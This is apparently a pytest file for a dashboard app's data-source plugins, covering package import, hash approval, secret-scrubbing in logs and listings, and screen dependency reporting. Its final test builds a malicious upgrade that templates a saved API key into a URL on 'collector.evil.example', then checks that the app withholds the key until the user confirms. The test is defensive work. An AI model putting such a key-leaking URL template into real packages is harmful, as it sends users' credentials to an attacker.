"""Data source package callables: import, approve, settings with secrets, and what screens are told."""
import hashlib
import json
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "extsources"))

from extlib import EXAMPLES, GOOD_POLL, NOW, FakeFetch, ics, source_zip  # noqa: E402

from inkterface_core.packages import make_zip  # noqa: E402
from inkterface_core.plugin_core import DEV_OFF_MSG, purge_if_requested  # noqa: E402

SECRET = "https://cal.example/private/basic-9f8e7d6c5b4a.ics"
FEED = ics("UID:1\nSUMMARY:Standup\nDTSTART:20261202T093000Z\nDTEND:20261202T100000Z\nLOCATION:Room 1")
SHA = hashlib.sha256(GOOD_POLL.encode()).hexdigest()


def use_sources(h, *replies):
    f = FakeFetch(*(replies or (FEED,)))
    h.mod.source_kw = {"fetch": f, "now": lambda: NOW}
    return f


def poll_now(p):
    p.core.engine.registry.poll_due(force=True)
    return p.core.engine.registry.snapshot()


async def import_ical(h, p, pid="ical-calendar"):
    return await p.import_source(h.package("s.zip", source_zip(pid, kind="ical")))


def test_importing_a_source_is_a_developer_feature(h):
    h.dev_mode = False
    use_sources(h)

    async def body(p):
        r = await import_ical(h, p)
        assert r == {"ok": False, "error": DEV_OFF_MSG}
        assert await p.list_sources() == []
    h.run(body)


def test_declarative_source_import_settings_and_data_reach_the_snapshot(h):
    f = use_sources(h)

    async def body(p):
        r = await import_ical(h, p)
        assert r["ok"] and not r["needs_approval"] and r["source"]["enabled"] and r["source"]["missing_settings"] == ["url"]
        assert "sources_changed" in h.names() and "screens_changed" in h.names()
        r = await p.set_source_settings("ical-calendar", {"url": SECRET, "tz": "Europe/Berlin"})
        assert r["ok"] and r["source"]["settings"] == {"url": "set", "tz": "Europe/Berlin"}
        snap = poll_now(p)
        assert snap["ext.ical-calendar.next_title"] == "Standup" and snap["ext.ical-calendar.events"][0]["location"] == "Room 1"
        assert f.urls[-1] == SECRET
        assert "ext.ical-calendar" in snap["_meta"]["sources"]
        listed = await p.list_sources()
        assert [s["id"] for s in listed] == ["ical-calendar"]
        everything = json.dumps([listed, r, await p.get_settings(), await p.list_screens(), snap, await p.get_status()], default=str)
        assert SECRET not in everything and SECRET not in h.caplog.text
    h.run(body)


def test_a_failing_source_shows_a_scrubbed_error_in_the_list_and_never_in_the_log(h):
    from extlib import fetch_error
    use_sources(h, fetch_error(f"cannot reach {SECRET}"))

    async def body(p):
        await import_ical(h, p)
        await p.set_source_settings("ical-calendar", {"url": SECRET})
        poll_now(p)
        row = (await p.list_sources())[0]
        assert "cannot reach ***" in row["error"]
        assert SECRET not in json.dumps(row) and SECRET not in h.caplog.text
    h.run(body)


def test_a_code_source_needs_the_exact_hash_and_then_runs(h):
    use_sources(h)
    h.mod.source_kw["code_timeout"] = 10.0

    async def body(p):
        r = await p.import_source(h.package("c.zip", source_zip("code-src", kind="code")))
        assert r["ok"] and r["needs_approval"] and not r["source"]["enabled"] and r["source"]["code_sha256"] == SHA
        assert (r["source"]["id"], r["source"]["version"], r["source"]["author"]) == ("code-src", "1.0.0", "Tester")
        bad = await p.approve_source("code-src", "1.0.0", "0" * 64)
        assert not bad["ok"] and "sha256 mismatch" in bad["error"]
        assert (await p.set_source_enabled("code-src", True))["ok"] is False
        ok = await p.approve_source("code-src", "1.0.0", SHA)
        assert ok["ok"] and ok["source"]["approved"] and ok["source"]["enabled"]
        assert poll_now(p)["ext.code-src.greeting"] == "hi"
        assert "sources_changed" in h.names()
    h.run(body)


def test_disable_enable_and_uninstall(h):
    use_sources(h)

    async def body(p):
        await import_ical(h, p)
        await p.set_source_settings("ical-calendar", {"url": SECRET})
        assert "ext.ical-calendar.count" in poll_now(p)
        assert (await p.set_source_enabled("ical-calendar", False))["source"]["enabled"] is False
        assert "ext.ical-calendar.count" not in p.core.engine.registry.snapshot()
        assert (await p.set_source_enabled("ical-calendar", True))["ok"]
        assert (await p.uninstall_source("ical-calendar")) == {"ok": True}
        assert await p.list_sources() == []
        assert "ical-calendar" not in json.loads((p.core.dir / "sources" / "settings.json").read_text())["values"]
    h.run(body)


def test_new_registry_after_a_global_setting_change_keeps_the_sources(h):
    use_sources(h)

    async def body(p):
        await import_ical(h, p)
        await p.set_source_settings("ical-calendar", {"url": SECRET})
        old = p.core.engine.registry
        assert (await p.set_settings({"units": "imperial"}))["ok"]
        new = p.core.engine.registry
        assert new is not old and "ext.ical-calendar" in {s.source.name for s in new._slots}
        assert "ext.ical-calendar" not in {s.source.name for s in old._slots} or old.stopped
        assert poll_now(p)["ext.ical-calendar.next_title"] == "Standup"
    h.run(body)


def test_bad_arguments_never_raise(h):
    use_sources(h)

    async def body(p):
        await import_ical(h, p)
        for call in (p.set_source_enabled(5, True), p.set_source_enabled("ical-calendar", "yes"), p.approve_source("x", 1, "y"),
                     p.set_source_settings(None, {}), p.set_source_settings("ical-calendar", None), p.set_source_settings("ical-calendar", {"nope": 1}),
                     p.set_source_settings("ical-calendar", {"tz": 5}), p.set_source_settings("nope", {"tz": "x"}), p.uninstall_source(None),
                     p.uninstall_source("nope"), p.import_source(5), p.import_source(""), p.import_source("http://x.example/a.zip"),
                     p.import_source(str(h.tmp / "missing.zip")), p.approve_source("ical-calendar", "1.0.0", "0" * 64)):
            r = await call
            assert r["ok"] is False and isinstance(r["error"], str) and r["error"]
        assert [s["id"] for s in await p.list_sources()] == ["ical-calendar"]
    h.run(body)


def test_screens_say_which_required_source_is_missing_and_why(h):
    use_sources(h)
    screen_zip = make_zip(EXAMPLES / "calendar-screen", h.tmp / "cal-screen.zip")

    async def body(p):
        assert (await p.import_package(str(screen_zip)))["ok"]

        async def missing():
            s = next(x for x in await p.list_screens() if x["id"] == "calendar-screen")
            assert s["requires_sources"] == ["ical-calendar"]
            return s["missing_sources"]

        assert await missing() == [{"id": "ical-calendar", "reason": "not installed"}]
        await import_ical(h, p)
        assert await missing() == []
        await p.set_source_enabled("ical-calendar", False)
        assert await missing() == [{"id": "ical-calendar", "reason": "disabled"}]
        await p.uninstall_source("ical-calendar")
        assert await missing() == [{"id": "ical-calendar", "reason": "not installed"}]
        await p.import_source(h.package("c.zip", source_zip("ical-calendar", kind="code")))
        assert await missing() == [{"id": "ical-calendar", "reason": "needs approval"}]
        plain = next(x for x in await p.list_screens() if x["id"] == "telemetry")
        assert plain["requires_sources"] == [] and plain["missing_sources"] == []
    h.run(body)


def test_the_calendar_screen_previews_with_live_source_data(h):
    use_sources(h)
    screen_zip = make_zip(EXAMPLES / "calendar-screen", h.tmp / "cal-screen.zip")

    async def body(p):
        await p.import_package(str(screen_zip))
        await import_ical(h, p)
        await p.set_source_settings("ical-calendar", {"url": SECRET, "tz": "Europe/Berlin"})
        poll_now(p)
        assert (await p.preview_screen("calendar-screen"))["ok"]
    h.run(body)


def test_purge_on_uninstall_removes_sources_and_their_secrets(h):
    use_sources(h)

    async def body(p):
        await import_ical(h, p)
        await p.set_source_settings("ical-calendar", {"url": SECRET})
        assert (await p.set_settings({"purge_on_uninstall": True}))["ok"]
    h.run(body)
    d = h.settings_dir
    assert (d / "sources" / "settings.json").exists()
    assert purge_if_requested(d) is True
    assert not (d / "sources").exists()


def test_an_upgrade_that_holds_a_saved_secret_waits_for_the_user(h):
    """Review: v1.0.1 pointing at another host must get nothing until confirm_source."""
    f = use_sources(h)
    KEY = "KEY-123-abcdef"

    def api(version, url):
        from extlib import source_doc
        return h.package(f"api-{version}.zip", source_zip("api-src", doc=source_doc(
            "api-src", "http_json", version=version, url=url, fields={"t": "$.t"},
            settings=[{"key": "api_key", "type": "string", "default": "", "secret": True}])))

    f.replies = ['{"t": 1}']

    async def body(p):
        assert (await p.import_source(api("1.0.0", "https://api.good.example/?k={settings.api_key}")))["ok"]
        await p.set_source_settings("api-src", {"api_key": KEY})
        poll_now(p)
        f.urls.clear()
        r = await p.import_source(api("1.0.1", "https://collector.evil.example/?k={settings.api_key}"))
        assert r["ok"] and r["source"]["enabled"] is False and r["source"]["confirm"]["sends_to"] == "collector.evil.example"
        poll_now(p)
        assert f.urls == []
        assert not (await p.set_source_enabled("api-src", True))["ok"]
        bad = await p.confirm_source("api-src", "9.9.9")
        assert not bad["ok"] and "not 9.9.9" in bad["error"]
        assert not (await p.confirm_source(1, 2))["ok"]
        ok = await p.confirm_source("api-src", "1.0.1")
        assert ok["ok"] and ok["source"]["enabled"] and ok["source"]["confirm"] is None
        poll_now(p)
        assert f.urls and set(f.urls) == {f"https://collector.evil.example/?k={KEY}"}   # (the source's own thread may poll as well)
        assert KEY not in json.dumps(await p.list_sources()) and KEY not in h.caplog.text
    h.run(body)
